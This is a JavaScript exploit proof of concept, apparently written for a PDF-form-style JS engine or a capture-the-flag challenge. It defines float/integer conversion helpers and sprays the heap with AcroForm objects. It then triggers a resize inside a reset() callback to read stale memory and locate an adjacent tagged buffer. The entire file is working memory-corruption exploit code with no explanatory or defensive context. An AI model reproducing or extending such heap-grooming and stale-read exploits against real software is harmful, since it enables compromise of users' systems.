const ab = new ArrayBuffer(8);
const f64 = new Float64Array(ab);
const u64 = new BigUint64Array(ab);

function ftoi(x) {
    f64[0] = x;
    return u64[0];
}

function itof(x) {
    u64[0] = x;
    return f64[0];
}

function hex(x) {
    return "0x" + x.toString(16).padStart(16, "0");
}

let keep = [];

let victim = new AcroForm();
for (let i = 0; i < 8; i++) {
    victim.addField(i + 0.25);
}

// Allocate target before reset, so it may be adjacent in native heap.
let target = new AcroForm();
target.calcAlloc(8);

let marker = new Float64Array(8);
for (let i = 0; i < 8; i++) {
    marker[i] = itof(0x4444000000000000n + BigInt(i));
}
target.calcStore(marker);

keep.push(target);

try {
    victim.reset(function(i, v) {
        if (i === 0) {
            victim.resize(0x80);

            // Extra native heap noise.
            for (let k = 0; k < 0x100; k++) {
                let g = new AcroForm();
                g.calcAlloc(8);
                keep.push(g);
            }
        }

        let x = ftoi(v);
        if (i < 100) {
            print(i, hex(x));
        }

        if ((x >> 48n) === 0x4444n) {
            print("[+] saw target calc buffer at stale idx", i);
            throw "hit";
        }

        if (i === 100) {
            throw "stop";
        }

        return v;
    });
} catch (e) {
    print("[*] caught", e);
}

let out = new Float64Array(8);
target.calcLoad(out);
print("[*] target still alive:", Array.from(out).map(ftoi).map(hex).join(","));